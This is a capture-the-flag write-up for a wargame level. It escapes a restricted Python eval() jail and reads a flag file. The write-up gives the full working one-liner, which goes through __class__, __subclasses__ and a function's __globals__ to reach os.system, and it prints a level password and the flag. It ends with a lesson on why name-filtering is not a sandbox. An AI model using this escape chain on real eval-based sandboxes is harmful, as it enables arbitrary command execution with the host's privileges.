Password to log in : wizelohxamaiuiia2uinaes4a   (the level06 flag)
Target : read /home/flag07/.flag by escaping a restricted Python eval() jail
and reaching the os module through Python's object hierarchy.


0. Goal and situation
---------------------
Logging in as level07 does not give a normal shell. We land at a prompt that
behaves oddly. The flag /home/flag07/.flag is readable only by flag07, so the
whole level is: understand this "shell", break out of it, and run a command
with flag07's rights.


1. Identify what the "shell" really is  (via /etc/passwd)
---------------------------------------------------------
cat /etc/passwd
    --> level07:x:2007:2007::/home/level07:/opt/snowcrash/level07/jail.py
        flag07:x:2107:2107::/home/flag07:/usr/sbin/nologin
    --> The last field of a passwd line is the LOGIN SHELL. For level07 it is
        /opt/snowcrash/level07/jail.py - not /bin/bash. So when level07 logs
        in, the system runs this Python program as the shell. That is exactly
        why our input is being interpreted as Python: the jail IS the shell.
    --> flag07's shell is /usr/sbin/nologin -> we cannot su/login into flag07
        directly; the only way to flag07 is through this jail program.
Reason to move on: the "shell" is a Python program. Next we probe how much of
Python it actually lets us use.


2. Confirm it is a restricted Python eval()
-------------------------------------------
groups
    --> Validator: name 'groups' is not defined
    --> The program is called "Validator"; it catches exceptions and reprints
        their message behind "Validator:". The text "name 'groups' is not
        defined" is verbatim Python's NameError wording -> input runs as Python.

1+1
    --> 2
    --> It returns the VALUE of an expression -> it is evaluating expressions
        (eval), not just executing statements (exec, which returns nothing).

__name__
    --> Validator: name '__name__' is not defined
    --> Even __name__ is gone -> the global namespace has been emptied on
        purpose (no os, open, __import__, builtins by name).

x = 5     (and: import os)
    --> Validator: invalid syntax
    --> A plain assignment / import is a STATEMENT. eval() only accepts a single
        EXPRESSION and rejects statements with SyntaxError. This confirms eval,
        and it fixes our constraint: the whole exploit must be ONE expression -
        no assignments, no imports, no ';'.


3. The plan
-----------
Removing NAMES does not remove the OBJECTS. The os module still exists in
memory; it just has no name we can type. The jail blocked names but NOT
attribute access ('.something'). So: start from a literal we are allowed to
type, climb Python's object graph via attributes until we reach os, all as one
expression.


4. Climb from a literal up to every loaded class
------------------------------------------------
().__class__
    --> <class 'tuple'>              # every object knows its class
().__class__.__bases__[0]
    --> <class 'object'>             # every class lists its parents; object is the root
().__class__.__bases__[0].__subclasses__()
    --> [ ...hundreds of classes... ]  # object can list every class loaded in memory
    --> Among them: <class 'prisonlib._NodeBase'>, <class 'prisonlib._RegistryMixin'>
    --> prisonlib is the module that implements this jail. Its own classes are
        sitting in memory, reachable even though their names were stripped.
Reason to move on: these classes were defined inside prisonlib, which almost
certainly imported os for itself. If we can step into that module's namespace,
we inherit its imports.


5. Isolate the jail's own classes
---------------------------------
[c for c in ().__class__.__bases__[0].__subclasses__() if 'prisonlib' in str(c)]
    --> [<class 'prisonlib._NodeBase'>, <class 'prisonlib._RegistryMixin'>]
    --> A list comprehension that keeps only classes whose text form contains
        'prisonlib'. [0] takes _NodeBase.


6. Find a REAL Python function inside that class
------------------------------------------------
[c for c in ().__class__.__bases__[0].__subclasses__() if 'prisonlib' in str(c)][0].__dict__
    --> shows functions defined IN the class: identity, probe (in _NodeBase);
        register, lookup, deregister (in _RegistryMixin)
    --> Why we need this: the bridge to a module's imports is a function's
        __globals__ attribute. But methods INHERITED from object are written in
        C (wrapper_descriptor) and have NO __globals__. We must pick a function
        actually written in Python inside prisonlib, e.g. 'probe'. .__dict__
        gives the class's OWN attributes (not inherited ones).


7. Leak the os module from the function's globals
-------------------------------------------------
[c for c in ().__class__.__bases__[0].__subclasses__() if 'prisonlib' in str(c)][0].__dict__['probe'].__globals__.keys()
    --> dict_keys([... 'os' ...])
    --> A Python function's __globals__ is the ENTIRE global namespace of the
        module it was defined in - including that module's imports. prisonlib
        imported os for its own use, so 'os' is here, untouched by the scrubbing
        done to our namespace. We can now reach it as __globals__['os'].


8. Verify which user we run as (go / no-go)
-------------------------------------------
[c for c in ().__class__.__bases__[0].__subclasses__() if 'prisonlib' in str(c)][0].__dict__['probe'].__globals__['os'].system('id')
    --> uid/gid show flag07 -> commands run with flag07's privileges
        (confirm the exact uid in your own run before trusting the final step).
    --> Why first: os.system is useless for the flag if we are still level07.
        A harmless 'id' confirms privilege before firing the real command.
        (The jail runs with flag07's rights because jail.py is flag07's
        program, launched as the login shell - same privilege idea as level06's
        SUID raven.)


9. Read the flag
----------------
[c for c in ().__class__.__bases__[0].__subclasses__() if 'prisonlib' in str(c)][0].__dict__['probe'].__globals__['os'].system('cat /home/flag07/.flag')
    --> fiumuikeil8rung8ahcuiperb
    --> os.system prints its command's output straight to the terminal, so the
        flag appears directly - no temp file needed (unlike level06), because we
        already have flag07's read rights and live output.


The full one-liner (read left to right)
----------------------------------------
()                     # a literal we are allowed to type
 .__class__            # -> tuple
 .__bases__[0]         # -> object (root of all types)
 .__subclasses__()     # -> every class loaded in memory
[filter 'prisonlib']   # keep only the jail's own classes
[0]                    # take _NodeBase
 .__dict__['probe']    # a real Python function defined in it
 .__globals__['os']    # that module's globals -> its imported os
 .system('cat /home/flag07/.flag')   # run a command as flag07


The vulnerability
-----------------
The Validator evaluates user input with Python eval() and empties the global
namespace (no __builtins__, __name__, os, open, __import__ by name) to block
direct access to dangerous functions. But that only hides NAMES. It does not
stop navigation through Python's object hierarchy, which exists independently
of the namespace:

  - a literal (()) exposes its class, then the universal base class object;
  - object.__subclasses__() lists every class loaded in memory, including the
    jail's own prisonlib classes;
  - a real Python function in those classes has __globals__, exposing its
    module's full namespace - including internal imports like os;
  - os.system() then runs arbitrary commands with the host process's privileges
    (flag07).

Lesson: restricting a Python eval() by filtering only the visible names is
insufficient. As long as the user can build any object, they can walk the class
hierarchy (__class__ -> __bases__ -> __subclasses__) to untouched internal
modules and extract their imports via __globals__. A robust sandbox must
restrict attribute access itself (__class__, __bases__, __subclasses__,
__globals__), not just the starting namespace - and eval() on untrusted input
should not be used as a security boundary at all.

Flag : fiumuikeil8rung8ahcuiperb   (becomes the level08 password)